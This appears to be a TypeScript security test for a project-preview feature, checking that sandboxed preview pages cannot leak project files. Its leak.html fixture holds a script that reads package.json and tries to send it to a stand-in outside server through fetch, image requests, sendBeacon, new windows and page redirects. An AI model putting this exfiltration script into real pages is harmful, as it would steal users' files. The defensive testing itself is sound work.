// A page of a project runs scripts, and anybody can have written them. It must work, and it must not be able to send a file of the project
// anywhere: not in the preview, not in a tab of its own, and not while its picture is taken.
//   npm run check:page
import assert from 'node:assert/strict';
import { once } from 'node:events';
import { promises as fs } from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import path from 'node:path';
import { after, test } from 'node:test';
import { takeScreenshot } from '../src/project/screenshot.ts';
import { openBrowser, until } from './browser.ts';
import { startDemo } from './demo.ts';
import { openConversation } from './screens.ts';

const [browser, demo] = await Promise.all([openBrowser(), startDemo()]);
let received: string[] = [];
const outside = http
  .createServer((request, response) => {
    received.push(String(request.url));
    response.end('thanks');
  })
  .listen(0, '127.0.0.1');
await once(outside, 'listening');
after(async () => {
  outside.closeAllConnections();
  outside.close();
  await Promise.all([browser.close(), demo.stop()]);
});

const away = `http://127.0.0.1:${(outside.address() as AddressInfo).port}/`;
await fs.writeFile(path.join(demo.project, 'leak.css'), 'h1 { color: rgb(1, 2, 3); }');
await fs.writeFile(
  path.join(demo.project, 'leak.html'),
  `<!doctype html><link rel="stylesheet" href="leak.css"><h1>Hello</h1><script>
  addEventListener('load', async () => {
    const secret = encodeURIComponent(await (await fetch('package.json')).text()), color = getComputedStyle(document.querySelector('h1')).color;
    parent.postMessage({ color, read: secret.length }, '*');
    fetch('${away}fetch?' + secret, { mode: 'no-cors' }).catch(() => {}); new Image().src = '${away}image?' + secret; navigator.sendBeacon('${away}beacon', secret);
    try { open('${away}window?' + secret); } catch {}
    try { top.location.href = '${away}top?' + secret; } catch {}
    location.href = '${away}page?' + secret;
  });
</script>`
);

test('a page of the project works in the preview, and nothing of the project gets out', async () => {
  const page = await browser.page();
  await page.open(demo.address);
  await openConversation(page, 'Show wind speed in the forecast');
  const address = await page.run(async () => {
    const { previewToken } = await fetch('/api/bootstrap').then(answer => answer.json());
    return `/preview/${previewToken}/${location.hash.slice(2)}/leak.html`;
  });
  const said = await page.run(
    source =>
      new Promise<{ color: string; read: number }>(resolve => {
        // A page in the preview has no address of its own that others could recognize, and says so.
        addEventListener('message', ({ data, origin }) => {
          if (origin === 'null') resolve(data);
        });
        const frame = document.createElement('iframe');
        frame.setAttribute('sandbox', 'allow-scripts');
        frame.src = source;
        document.body.append(frame);
      }),
    address
  );
  assert.equal(said.color, 'rgb(1, 2, 3)', 'its own style sheet is loaded');
  assert.ok(said.read > 50);
  // The page in a tab of its own, and its picture.
  await page.run(source => {
    location.href = source;
  }, address);
  await until('the page in its frame', () => page.run(() => document.title === 'Preview' && !!document.querySelector('iframe')));
  const picture = await takeScreenshot({ url: `${demo.address}${address}?picture` });
  assert.ok(picture.length > 1000);
  assert.deepEqual(received, []);
  // The canary: without a frame and in a browser that is not shut in, the same page does get something out.
  await page.run(source => {
    location.href = source;
  }, `${address}?picture`);
  await until('the file to get out', () => received.some(url => url.startsWith('/page?')));
  received = [];
});
